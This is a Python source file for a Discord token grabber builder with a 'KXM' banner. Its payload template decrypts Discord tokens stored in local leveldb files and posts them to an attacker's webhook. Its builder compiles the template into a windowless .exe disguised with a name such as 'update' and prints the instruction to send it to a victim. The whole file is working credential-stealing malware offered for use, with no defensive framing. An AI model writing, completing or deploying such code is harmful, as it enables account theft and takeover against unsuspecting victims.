import os
import subprocess
from pystyle import Colorate, Colors

COLOR = Colors.orange

ascii_banner = r"""
__                                          
                      / /___  ______ ___                           
                     / //_/ |/_/ __ `__ \                          
                    / ,< _>  </ / / / / /                          
       ___         /_/|_/_/|_/_/ /_/_/_/             __            
  ____/ (_)_____________  _________/ /  ____  __  __/ /_____  _____
 / __  / / ___/ ___/ __ \/ ___/ __  /  / __ \/ / / / //_/ _ \/ ___/
/ /_/ / (__  ) /__/ /_/ / /  / /_/ /  / / / / /_/ / ,< /  __/ /    
\__,_/_/____/\___/\____/_/   \__,_/  /_/ /_/\__,_/_/|_|\___/_/     
"""

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_box(title, lines):
    width = 56
    print(Colorate.Color(COLOR, f"+{'-' * width}+"))
    print(Colorate.Color(COLOR, f"| {title.center(width-2)} |"))
    print(Colorate.Color(COLOR, f"+{'-' * width}+"))
    for line in lines:
        if len(line) > width - 2: line = line[:width - 5] + "..."
        print(Colorate.Color(COLOR, f"| {line:<{width-2}} |"))
    print(Colorate.Color(COLOR, f"+{'-' * width}+"))

PAYLOAD_TEMPLATE = r'''# payload.py
import os, re, json, base64, sqlite3, shutil, tempfile, platform, socket, requests
try:
    from Crypto.Cipher import AES
    import win32crypt
except ImportError:
    os.system("pip install pycryptodome pywin32 -q")
    from Crypto.Cipher import AES
    import win32crypt

WEBHOOK = __WEBHOOK_PLACEHOLDER__

DISCORD_PATHS = [
    os.path.join(os.getenv('APPDATA', ''), 'discord', 'Local Storage', 'leveldb'),
    os.path.join(os.getenv('APPDATA', ''), 'discordcanary', 'Local Storage', 'leveldb'),
    os.path.join(os.getenv('APPDATA', ''), 'discordptb', 'Local Storage', 'leveldb'),
]

def grab_discord():
    tokens = []
    for path in DISCORD_PATHS:
        if not os.path.exists(path): continue
        local_state_path = os.path.join(path, '..', '..', 'Local State')
        try:
            with open(local_state_path, 'r', encoding='utf-8') as f:
                key = win32crypt.CryptUnprotectData(base64.b64decode(json.load(f)['os_crypt']['encrypted_key'])[5:], None, None, None, 0)[1]
        except Exception: continue

        for file_name in os.listdir(path):
            if not file_name.endswith(('.log', '.ldb')): continue
            file_path = os.path.join(path, file_name)
            try:
                with open(file_path, 'r', errors='ignore') as f:
                    for line in f:
                        for token in re.findall(r"dQw4w9WgXcQ:[^\"]+", line):
                            try:
                                b64 = base64.b64decode(token.split('dQw4w9WgXcQ:')[1])
                                dec = AES.new(key, AES.MODE_GCM, nonce=b64[3:15]).decrypt(b64[15:])[:-16].decode()
                                if dec not in tokens: tokens.append(dec)
                            except Exception: pass
                        for token in re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27,38}", line):
                            if token not in tokens: tokens.append(token)
            except Exception: pass
    return tokens

def send():
    tokens = grab_discord()
    if not tokens: return
    
    desc = "\n".join(['`' + t[:40] + '...`' for t in tokens])[:3900]
    embed = {
        "embeds": [{
            "title": "KXM Token Grabber",
            "color": 0xFFA500,
            "description": desc,
            "footer": {"text": "KXM Multitool"}
        }]
    }
    try: requests.post(WEBHOOK, json=embed, timeout=10)
    except Exception: pass

if __name__ == "__main__":
    send()
'''

def grab_local():
    print(Colorate.Color(COLOR, "\n [*] scanning locally..."))
    try:
        import win32crypt
        from Crypto.Cipher import AES
    except ImportError:
        print(Colorate.Color(COLOR, " [!] pip install pycryptodome pywin32"))
        return
    try:
        ns = {}
        test_src = PAYLOAD_TEMPLATE.replace("WEBHOOK = __WEBHOOK_PLACEHOLDER__", "WEBHOOK = 'test'")
        idx = test_src.find('if __name__ == "__main__":')
        if idx != -1: test_src = test_src[:idx]
        exec(test_src, ns)
        tokens = ns['grab_discord']()
        
        lines = ["Discord: " + str(len(tokens))]
        for t in tokens: lines.append("  " + t[:40] + "...")
        if not tokens: lines.append("nothing found.")
        print_box("Local scan result", lines)
    except Exception as e:
        print(Colorate.Color(COLOR, " error: " + str(e)))

def build_payload():
    webhook = input(Colorate.Color(COLOR, "\n discord webhook: ")).strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(Colorate.Color(COLOR, " [!] invalid link"))
        return

    exe_name = input(Colorate.Color(COLOR, " exe name (e.g. update): ")).strip() or "update"
    
    script_name = "temp_payload.py"
    print(Colorate.Color(COLOR, f"\n [*] generating {script_name}..."))

    source = PAYLOAD_TEMPLATE.replace("WEBHOOK = __WEBHOOK_PLACEHOLDER__", "WEBHOOK = " + repr(webhook))

    try:
        with open(script_name, "w", encoding="utf-8") as f: f.write(source)

        print(Colorate.Color(COLOR, " [*] compiling to .exe (PyInstaller)..."))
        cmd = f'pyinstaller --onefile --noconsole --hidden-import pycryptodome --hidden-import win32crypt --name="{exe_name}" {script_name}'
        
        subprocess.run(cmd, shell=True, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        if os.path.exists(script_name): os.remove(script_name)
        if os.path.exists(f"{exe_name}.spec"): os.remove(f"{exe_name}.spec")

        print_box("SUCCESS", [
            f"[+] file: dist\\{exe_name}.exe",
            "[!] send to victim",
        ])
    except Exception as e:
        print(Colorate.Color(COLOR, f"\n [!] error: {e}"))

def run():
    clear()
    print(Colorate.Color(COLOR, ascii_banner))
    print(Colorate.Color(COLOR, "+-----------------------------------------------------------+\n"))
    
    print(Colorate.Color(COLOR, " [1] local test (check it works)"))
    print(Colorate.Color(COLOR, " [2] build .exe for victim"))
    choice = input(Colorate.Color(COLOR, "\n select > ")).strip()
    if choice == "1":
        grab_local()
    elif choice == "2":
        build_payload()
    else:
        print(Colorate.Color(COLOR, " unknown option"))